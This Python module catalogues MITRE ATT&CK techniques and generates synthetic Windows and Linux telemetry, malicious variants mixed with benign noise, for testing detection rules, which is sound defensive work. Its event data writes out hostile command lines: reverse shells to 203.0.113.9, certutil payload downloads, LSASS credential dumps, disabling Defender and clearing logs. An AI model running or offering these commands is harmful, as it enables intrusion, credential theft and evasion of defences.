"""MITRE ATT&CK technique catalog and deterministic synthetic telemetry generator.

Each technique has a baseline variant (the textbook form) and evasion variants
(real-world tradecraft that naive rules miss). Each variant may carry fix hints:
the indicator a rule would need to also catch that variant. A benign corpus
contains realistic admin/vendor activity, including deliberate false-positive
traps, so noise is measured honestly.
"""
from __future__ import annotations

import random
from dataclasses import dataclass, field
from datetime import datetime, timedelta, timezone

CATALOG_VERSION = "2026.12-1"

TACTIC_ORDER = ["initial_access", "execution", "persistence", "privilege_escalation", "defense_evasion",
                "credential_access", "discovery", "lateral_movement", "collection", "command_and_control",
                "exfiltration", "impact"]

PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
CMD = "C:\\Windows\\System32\\cmd.exe"
EXPLORER = "C:\\Windows\\explorer.exe"
B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"


@dataclass
class Variant:
    name: str
    kind: str  # baseline | evasion
    category: str
    event: dict
    hints: list[tuple[str, str]] = field(default_factory=list)
    product: str = "windows"


@dataclass
class Technique:
    id: str
    name: str
    tactic: str
    criticality: int  # 1..5
    variants: list[Variant]


def pc(image, cmd, parent=CMD, ofn=None, user=None, product="windows"):
    e = {"EventID": 1, "Image": image, "CommandLine": cmd, "ParentImage": parent}
    if product == "windows":
        e["OriginalFileName"] = ofn or image.split("\\")[-1]
        e["IntegrityLevel"] = "High"
    if user:
        e["User"] = user
    return e


def pa(source, target, access):
    return {"EventID": 10, "SourceImage": source, "TargetImage": target, "GrantedAccess": access}


def reg(image, target, details):
    return {"EventID": 13, "EventType": "SetValue", "Image": image, "TargetObject": target, "Details": details}


def V(name, kind, event, hints=(), category="process_creation", product="windows"):
    return Variant(name, kind, category, event, list(hints), product)


RUNKEY = "HKU\\S-1-5-21-3623811015-3361044348-30300820-1013\\Software\\Microsoft\\Windows\\CurrentVersion"

CATALOG: dict[str, Technique] = {t.id: t for t in [
    Technique("T1059.001", "PowerShell encoded command", "execution", 4, [
        V("powershell -EncodedCommand", "baseline", pc(PS, f"powershell.exe -NoProfile -EncodedCommand {B64}", EXPLORER),
          [("CommandLine|contains", "-EncodedCommand")]),
        V("short flag -enc", "evasion", pc(PS, f"powershell -nop -w hidden -enc {B64}"), [("CommandLine|contains", "-enc ")]),
        V("short flag -ec", "evasion", pc(PS, f"powershell.exe -ec {B64}"), [("CommandLine|contains", "-ec ")]),
        V("single-letter -e", "evasion", pc(PS, f"powershell -w 1 -e {B64}"), [("CommandLine|contains", " -e ")]),
        V("slash form /enc", "evasion", pc(PS, f"powershell /enc {B64}"), [("CommandLine|contains", "/enc ")]),
        V("PowerShell 7 (pwsh)", "evasion", pc("C:\\Program Files\\PowerShell\\7\\pwsh.exe", f"pwsh -EncodedCommand {B64}"),
          [("Image|endswith", "\\pwsh.exe")]),
        V("32-bit SysWOW64 path", "evasion",
          pc("C:\\Windows\\SysWOW64\\WindowsPowerShell\\v1.0\\powershell.exe", f"powershell -EncodedCommand {B64}"),
          [("Image|endswith", "\\powershell.exe")]),
        V("mixed-case flags", "evasion", pc(PS, f"PoWeRsHeLl.ExE -eNcOdEdCoMmAnD {B64}")),
        V("renamed powershell binary", "evasion",
          pc("C:\\Users\\Public\\svch0st.exe", f"svch0st.exe -EncodedCommand {B64}", ofn="PowerShell.EXE"),
          [("OriginalFileName", "PowerShell.EXE")]),
    ]),
    Technique("T1003.001", "LSASS memory dump", "credential_access", 5, [
        V("procdump -ma lsass.exe", "baseline", pc("C:\\Tools\\procdump64.exe", "procdump64.exe -accepteula -ma lsass.exe C:\\Temp\\l.dmp"),
          [("CommandLine|contains", "lsass")]),
        V("comsvcs.dll MiniDump", "evasion",
          pc("C:\\Windows\\System32\\rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\out.dmp full"),
          [("CommandLine|contains", "MiniDump")]),
        V("comsvcs.dll by ordinal #24", "evasion",
          pc("C:\\Windows\\System32\\rundll32.exe", "rundll32.exe comsvcs.dll #24 624 C:\\temp\\x.dmp full"),
          [("CommandLine|contains", "comsvcs")]),
        V("procdump by PID", "evasion", pc("C:\\Tools\\procdump.exe", "procdump.exe -accepteula -ma 624 C:\\Temp\\p.dmp"),
          [("CommandLine|contains", " -ma ")]),
        V("handle with 0x1010 (mimikatz)", "baseline", pa("C:\\Users\\Public\\m.exe", "C:\\Windows\\system32\\lsass.exe", "0x1010"),
          [("GrantedAccess", "0x1010")], category="process_access"),
        V("full-access handle 0x1FFFFF", "evasion", pa("C:\\Users\\Public\\x.exe", "C:\\Windows\\system32\\lsass.exe", "0x1fffff"),
          [("GrantedAccess", "0x1fffff")], category="process_access"),
    ]),
    Technique("T1053.005", "Scheduled task creation", "persistence", 3, [
        V("schtasks /create", "baseline",
          pc("C:\\Windows\\System32\\schtasks.exe", 'schtasks.exe /create /sc minute /mo 5 /tn Updater /tr "C:\\Users\\Public\\upd.exe"'),
          [("CommandLine|contains", "/create")]),
        V("uppercase /CREATE", "evasion", pc("C:\\Windows\\System32\\schtasks.exe", 'SCHTASKS /CREATE /SC ONLOGON /TN Sync /TR "C:\\ProgramData\\s.exe"')),
        V("dash form -create", "evasion",
          pc("C:\\Windows\\System32\\schtasks.exe", 'schtasks -create -sc daily -tn Health -tr "C:\\ProgramData\\h.exe"'),
          [("CommandLine|contains", "-create")]),
        V("XML task import", "evasion", pc("C:\\Windows\\System32\\schtasks.exe", "schtasks /Create /XML C:\\Temp\\t.xml /TN Telemetry")),
    ]),
    Technique("T1218.011", "Rundll32 proxy execution", "defense_evasion", 3, [
        V("rundll32 javascript:", "baseline",
          pc("C:\\Windows\\System32\\rundll32.exe", 'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";document.write()'),
          [("CommandLine|contains", "javascript:")]),
        V("url.dll OpenURL", "evasion", pc("C:\\Windows\\System32\\rundll32.exe", "rundll32.exe url.dll,OpenURL http://203.0.113.4/p.hta"),
          [("CommandLine|contains", "url.dll")]),
        V("DLL from user Temp", "evasion",
          pc("C:\\Windows\\System32\\rundll32.exe", "rundll32 C:\\Users\\sara.k\\AppData\\Local\\Temp\\a.dll,Start"),
          [("CommandLine|contains", "\\AppData\\Local\\Temp\\")]),
        V("rundll32 vbscript:", "evasion", pc("C:\\Windows\\System32\\rundll32.exe", 'rundll32.exe vbscript:"\\..\\mshtml,#135 "'),
          [("CommandLine|contains", "vbscript:")]),
    ]),
    Technique("T1547.001", "Registry Run key persistence", "persistence", 3, [
        V("HKCU Run key to AppData", "baseline",
          reg("C:\\Windows\\System32\\reg.exe", RUNKEY + "\\Run\\Updater", "C:\\Users\\sara.k\\AppData\\Roaming\\upd.exe"),
          [("TargetObject|contains", "\\CurrentVersion\\Run\\")], category="registry_set"),
        V("RunOnce key", "evasion",
          reg("C:\\Windows\\System32\\reg.exe", RUNKEY + "\\RunOnce\\Init", "C:\\ProgramData\\init.exe"),
          [("TargetObject|contains", "\\CurrentVersion\\RunOnce\\")], category="registry_set"),
        V("Wow6432Node Run key", "evasion",
          reg(PS, "HKLM\\SOFTWARE\\Wow6432Node\\Microsoft\\Windows\\CurrentVersion\\Run\\Svc", "C:\\ProgramData\\svc.exe"),
          category="registry_set"),
        V("Policies\\Explorer\\Run", "evasion",
          reg("C:\\Windows\\System32\\reg.exe", RUNKEY + "\\Policies\\Explorer\\Run\\Helper", "C:\\Users\\Public\\helper.exe"),
          [("TargetObject|contains", "\\Policies\\Explorer\\Run\\")], category="registry_set"),
    ]),
    Technique("T1070.001", "Clear Windows event logs", "defense_evasion", 4, [
        V("wevtutil cl Security", "baseline", pc("C:\\Windows\\System32\\wevtutil.exe", "wevtutil.exe cl Security"),
          [("CommandLine|contains", " cl ")]),
        V("wevtutil clear-log", "evasion", pc("C:\\Windows\\System32\\wevtutil.exe", "wevtutil clear-log System"),
          [("CommandLine|contains", "clear-log")]),
        V("uppercase CL", "evasion", pc("C:\\Windows\\System32\\wevtutil.exe", 'WEVTUTIL CL "Windows PowerShell"')),
        V("PowerShell Clear-EventLog", "evasion", pc(PS, "powershell Clear-EventLog -LogName Security,System"),
          [("CommandLine|contains", "Clear-EventLog")]),
    ]),
    Technique("T1105", "Ingress tool transfer via certutil", "command_and_control", 3, [
        V("certutil -urlcache -f", "baseline",
          pc("C:\\Windows\\System32\\certutil.exe", "certutil.exe -urlcache -split -f http://198.51.100.7/a.exe C:\\Users\\Public\\a.exe"),
          [("CommandLine|contains", "urlcache")]),
        V("slash form /urlcache", "evasion", pc("C:\\Windows\\System32\\certutil.exe", "certutil /urlcache /f http://198.51.100.7/b.ps1 b.ps1")),
        V("-verifyctl download", "evasion",
          pc("C:\\Windows\\System32\\certutil.exe", "certutil -verifyctl -f -split http://198.51.100.7/c.exe"),
          [("CommandLine|contains", "verifyctl")]),
        V("renamed certutil", "evasion",
          pc("C:\\Users\\Public\\cu.exe", "cu.exe -urlcache -f http://198.51.100.7/d.exe d.exe", ofn="CertUtil.exe"),
          [("OriginalFileName", "CertUtil.exe")]),
    ]),
    Technique("T1087.002", "Domain account discovery", "discovery", 2, [
        V("net group Domain Admins /domain", "baseline", pc("C:\\Windows\\System32\\net.exe", 'net group "Domain Admins" /domain'),
          [("CommandLine|contains", "/domain")]),
        V("net1.exe", "evasion", pc("C:\\Windows\\System32\\net1.exe", "net1 user /domain"), [("Image|endswith", "\\net1.exe")]),
        V("uppercase /DOMAIN", "evasion", pc("C:\\Windows\\System32\\net.exe", "NET USER /DOMAIN")),
        V("abbreviated /do", "evasion", pc("C:\\Windows\\System32\\net.exe", 'net group "enterprise admins" /do'),
          [("CommandLine|contains", " /do")]),
    ]),
    Technique("T1136.001", "Create local account", "persistence", 4, [
        V("net user /add", "baseline", pc("C:\\Windows\\System32\\net.exe", "net user backdoor P@ssw0rd!2026 /add"),
          [("CommandLine|contains", "/add")]),
        V("net1 user /add", "evasion", pc("C:\\Windows\\System32\\net1.exe", "net1 user helpdesk2 Winter2026! /add"),
          [("Image|endswith", "\\net1.exe")]),
        V("PowerShell New-LocalUser", "evasion", pc(PS, "powershell New-LocalUser -Name svc_upd -NoPassword"),
          [("CommandLine|contains", "New-LocalUser")]),
    ]),
    Technique("T1562.001", "Disable Microsoft Defender", "defense_evasion", 5, [
        V("Set-MpPreference -DisableRealtimeMonitoring", "baseline",
          pc(PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $true"),
          [("CommandLine|contains", "DisableRealtimeMonitoring")]),
        V("sc stop WinDefend", "evasion", pc("C:\\Windows\\System32\\sc.exe", "sc stop WinDefend"), [("CommandLine|contains", "stop WinDefend")]),
        V("reg DisableAntiSpyware", "evasion",
          pc("C:\\Windows\\System32\\reg.exe",
             'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f'),
          [("CommandLine|contains", "DisableAntiSpyware")]),
        V("DisableIOAVProtection", "evasion", pc(PS, "powershell Set-MpPreference -DisableIOAVProtection 1"),
          [("CommandLine|contains", "DisableIOAVProtection")]),
    ]),
    Technique("T1059.004", "Unix shell reverse shell", "execution", 5, [
        V("bash /dev/tcp", "baseline",
          pc("/usr/bin/bash", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", "/usr/sbin/sshd", product="linux"),
          [("CommandLine|contains", "/dev/tcp/")], product="linux"),
        V("sh /dev/udp", "evasion", pc("/usr/bin/sh", "sh -i >& /dev/udp/203.0.113.9/53 0>&1", "/usr/bin/bash", product="linux"),
          [("CommandLine|contains", "/dev/udp/")], product="linux"),
        V("netcat -e /bin/sh", "evasion", pc("/usr/bin/nc", "nc -e /bin/sh 203.0.113.9 4444", "/usr/bin/bash", product="linux"),
          [("CommandLine|contains", " -e /bin/")], product="linux"),
        V("python socket shell", "evasion",
          pc("/usr/bin/python3", "python3 -c import socket,subprocess,os;s=socket.socket();s.connect(('203.0.113.9',443));"
             "os.dup2(s.fileno(),0);subprocess.call(['/bin/sh','-i'])", "/usr/bin/bash", product="linux"),
          [("CommandLine|contains", "socket.socket")], product="linux"),
    ]),
]}

# High-impact techniques tracked on the coverage field even without a synthetic corpus:
# if no rule covers them they show as blind spots.
WATCHLIST = [
    {"id": "T1110.003", "name": "Password spraying", "tactic": "credential_access", "criticality": 4},
    {"id": "T1021.004", "name": "Remote services: SSH", "tactic": "lateral_movement", "criticality": 4},
    {"id": "T1048", "name": "Exfiltration over alternative protocol", "tactic": "exfiltration", "criticality": 4},
    {"id": "T1486", "name": "Data encrypted for impact", "tactic": "impact", "criticality": 5},
]

# ---------------------------------------------------------------- benign corpus (incl. FP traps)

BENIGN_TEMPLATES: list[tuple[str, str, dict]] = [
    # (category, product, event)
    ("process_creation", "windows", pc(PS, "powershell.exe -NoProfile -File C:\\Scripts\\backup.ps1", "C:\\Windows\\System32\\svchost.exe")),
    ("process_creation", "windows", pc(PS, "powershell.exe -ExecutionPolicy Bypass -File C:\\Windows\\CCM\\SystemTemp\\inv.ps1",
                                       "C:\\Windows\\CCM\\CcmExec.exe")),
    ("process_creation", "windows", pc(PS, 'powershell.exe -File "C:\\Program Files\\MediaTools\\video-encode.ps1" -Recurse', EXPLORER)),
    ("process_creation", "windows", pc(PS, "powershell Get-MpComputerStatus", EXPLORER)),
    ("process_creation", "windows", pc(PS, "powershell Update-MpSignature", "C:\\Windows\\System32\\svchost.exe")),
    ("process_creation", "windows", pc("C:\\Program Files\\PowerShell\\7\\pwsh.exe", 'pwsh -c "Get-Date"', EXPLORER)),
    ("process_creation", "windows", pc("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                                       "chrome.exe --type=renderer --enable-features=NetworkService", EXPLORER)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\notepad.exe", "notepad.exe C:\\Users\\Public\\notes.txt", EXPLORER)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\taskmgr.exe", "taskmgr.exe /4", EXPLORER)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\WerFault.exe", "WerFault.exe -u -p 624 -s 512",
                                       "C:\\Windows\\System32\\svchost.exe")),
    ("process_creation", "windows", pc("C:\\Tools\\procdump64.exe", "procdump64.exe -accepteula -ma chrome.exe C:\\Dumps\\c.dmp", EXPLORER)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\schtasks.exe", "schtasks /query /fo LIST /v", CMD)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\schtasks.exe",
                                       'schtasks /create /tn GoogleUpdateTaskMachineUA /sc hourly /tr '
                                       '"C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe /ua"',
                                       "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe")),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\schtasks.exe",
                                       'schtasks /create /tn "OneDrive Standalone Update Task" /sc daily /tr '
                                       '"C:\\Program Files\\Microsoft OneDrive\\OneDriveStandaloneUpdater.exe"',
                                       "C:\\Program Files\\Microsoft OneDrive\\OneDriveSetup.exe")),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL desk.cpl", EXPLORER)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\rundll32.exe", "rundll32.exe printui.dll,PrintUIEntry /il", EXPLORER)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\rundll32.exe",
                                       "rundll32.exe C:\\Windows\\System32\\LogiLDA.dll,LogiFetch", EXPLORER)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\wevtutil.exe", "wevtutil qe Security /c:5 /f:text", CMD)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\wevtutil.exe", "wevtutil gl Application", CMD)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\wevtutil.exe", "wevtutil epl System C:\\Backup\\sys.evtx",
                                       "C:\\Program Files\\Veeam\\VeeamAgent.exe")),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\certutil.exe", "certutil -hashfile C:\\ISO\\setup.iso SHA256", CMD)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\certutil.exe", "certutil -verify C:\\Certs\\corp-root.cer", CMD)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\certutil.exe", "certutil.exe -urlcache * delete",
                                       "C:\\Windows\\CCM\\CcmExec.exe")),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\net.exe", "net use Z: \\\\fs01\\share", EXPLORER)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\net.exe", "net start", CMD)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\net.exe", "net user ali.h", CMD)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\net.exe", "net time /domain /set /y", "C:\\Windows\\System32\\gpscript.exe")),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\net.exe", 'net localgroup "Remote Desktop Users" helpdesk /add',
                                       "C:\\Program Files\\ManageEngine\\UEMS_Agent\\bin\\dcagentservice.exe")),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\sc.exe", "sc query WinDefend",
                                       "C:\\Program Files\\Zabbix Agent\\zabbix_agentd.exe")),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\sc.exe", "sc query state= all", CMD)),
    ("process_creation", "windows", pc("C:\\Windows\\System32\\reg.exe",
                                       'reg query "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender"', CMD)),
    ("process_creation", "linux", pc("/usr/bin/bash", "bash /opt/scripts/rotate-logs.sh", "/usr/sbin/cron", product="linux")),
    ("process_creation", "linux", pc("/usr/bin/nc", "nc -zv 10.20.0.5 22", "/usr/bin/bash", product="linux")),
    ("process_creation", "linux", pc("/usr/bin/python3", "python3 /opt/oss/manage.py runserver 0.0.0.0:8000", "/usr/lib/systemd/systemd",
                                     product="linux")),
    ("process_creation", "linux", pc("/usr/bin/systemctl", "systemctl status sshd", "/usr/bin/bash", product="linux")),
    ("process_creation", "linux", pc("/usr/bin/bash", "bash -c 'tail -n 200 /var/log/mme/mme.log'", "/usr/sbin/sshd", product="linux")),
    ("process_access", "windows", pa("C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe",
                                     "C:\\Windows\\system32\\lsass.exe", "0x1000")),
    ("process_access", "windows", pa("C:\\Windows\\System32\\svchost.exe", "C:\\Windows\\system32\\lsass.exe", "0x1400")),
    ("process_access", "windows", pa("C:\\Program Files\\CrowdStrike\\CSFalconService.exe", "C:\\Windows\\system32\\lsass.exe", "0x1fffff")),
    ("process_access", "windows", pa("C:\\Windows\\System32\\taskmgr.exe", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                                     "0x1fffff")),
    ("registry_set", "windows", reg("C:\\Program Files\\Microsoft OneDrive\\OneDriveSetup.exe", RUNKEY + "\\Run\\OneDrive",
                                    '"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe" /background')),
    ("registry_set", "windows", reg("C:\\Windows\\System32\\svchost.exe",
                                    "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\SecurityHealth",
                                    "%windir%\\system32\\SecurityHealthSystray.exe")),
    ("registry_set", "windows", reg("C:\\Users\\sara.k\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe",
                                    RUNKEY + "\\Run\\com.squirrel.Teams.Teams",
                                    'C:\\Users\\sara.k\\AppData\\Local\\Microsoft\\Teams\\Update.exe --processStart "Teams.exe"')),
    ("registry_set", "windows", reg(EXPLORER, RUNKEY + "\\Explorer\\RecentDocs\\.docx", "binary")),
]

WIN_HOSTS = [f"ws-{i:03d}" for i in range(1, 41)] + ["srv-app-01", "srv-app-02", "srv-file-01", "dc-01", "dc-02"]
LINUX_HOSTS = ["core-mme-01", "core-sgw-01", "hss-01", "oss-app-01", "oss-db-01"]
WIN_USERS = ["CORP\\ali.h", "CORP\\sara.k", "CORP\\omar.j", "CORP\\noor.a", "CORP\\admin.it", "NT AUTHORITY\\SYSTEM",
             "CORP\\svc_backup"]
LINUX_USERS = ["oss", "deploy", "root", "mme"]
EPOCH = datetime(2026, 12, 1, 8, 0, 0, tzinfo=timezone.utc)


def _stamp(e: dict, rng: random.Random, product: str, host: str | None = None, user: str | None = None,
           t: datetime | None = None) -> dict:
    ev = dict(e)
    if product == "windows":
        ev.setdefault("Channel", "Microsoft-Windows-Sysmon/Operational")
        ev["Computer"] = host or rng.choice(WIN_HOSTS)
        if "User" not in ev and ev.get("EventID") != 10:
            ev["User"] = user or rng.choice(WIN_USERS)
    else:
        ev["Computer"] = host or rng.choice(LINUX_HOSTS)
        if "User" not in ev:
            ev["User"] = user or rng.choice(LINUX_USERS)
        ev["Platform"] = "linux"
    ev["ProcessId"] = rng.randint(1000, 65000)
    ev["UtcTime"] = (t or EPOCH + timedelta(seconds=rng.randint(0, 86400))).strftime("%Y-%m-%dT%H:%M:%S.000Z")
    return ev


def variant_corpus(techniques: list[str], seed: int = 7) -> list[tuple[dict, Variant, str]]:
    """Malicious events: (event, variant, technique_id). One event per variant plus a repeat of each baseline."""
    rng = random.Random(seed)
    out = []
    for tid in techniques:
        t = CATALOG.get(tid)
        if not t:
            continue
        for v in t.variants:
            out.append((_stamp(v.event, rng, v.product), v, tid))
            if v.kind == "baseline":
                out.append((_stamp(v.event, rng, v.product), v, tid))
    return out


def benign_corpus(n: int = 450, seed: int = 11) -> list[tuple[dict, str, str]]:
    """Benign events: (event, category, product). Every template appears at least once."""
    rng = random.Random(seed)
    out = [(_stamp(e, rng, p), c, p) for c, p, e in BENIGN_TEMPLATES]
    while len(out) < n:
        c, p, e = rng.choice(BENIGN_TEMPLATES)
        out.append((_stamp(e, rng, p), c, p))
    return out


def catalog_summary() -> list[dict]:
    return [{"id": t.id, "name": t.name, "tactic": t.tactic, "criticality": t.criticality,
             "variants": len(t.variants), "evasions": sum(v.kind == "evasion" for v in t.variants)}
            for t in CATALOG.values()]


# ---------------------------------------------------------------- attack scenarios for live demo

def scenario(name: str = "apt-intrusion", seed: int = 2026, benign: int = 300) -> list[dict]:
    """A realistic kill chain mixed with benign noise, time-ordered."""
    rng = random.Random(seed)
    t0 = EPOCH + timedelta(hours=2)
    chain_win = [("T1059.001", "short flag -enc"), ("T1087.002", "net group Domain Admins /domain"),
                 ("T1105", "certutil -urlcache -f"), ("T1003.001", "comsvcs.dll MiniDump"),
                 ("T1547.001", "HKCU Run key to AppData"), ("T1070.001", "wevtutil cl Security")]
    chain_lin = [("T1059.004", "bash /dev/tcp")]
    events = []
    if name in ("apt-intrusion", "telecom-core"):
        for i, (tid, vname) in enumerate(chain_win if name == "apt-intrusion" else []):
            v = next(x for x in CATALOG[tid].variants if x.name == vname)
            events.append(_stamp(v.event, rng, "windows", "ws-017", "CORP\\sara.k", t0 + timedelta(minutes=4 * i)))
        for i, (tid, vname) in enumerate(chain_lin):
            v = next(x for x in CATALOG[tid].variants if x.name == vname)
            events.append(_stamp(v.event, rng, "linux", "core-mme-01", "deploy", t0 + timedelta(minutes=30 + i)))
    else:
        raise ValueError("unknown scenario")
    for e, _, _ in benign_corpus(benign, seed=seed + 1):
        events.append(e)
    events.sort(key=lambda e: e["UtcTime"])
    return events
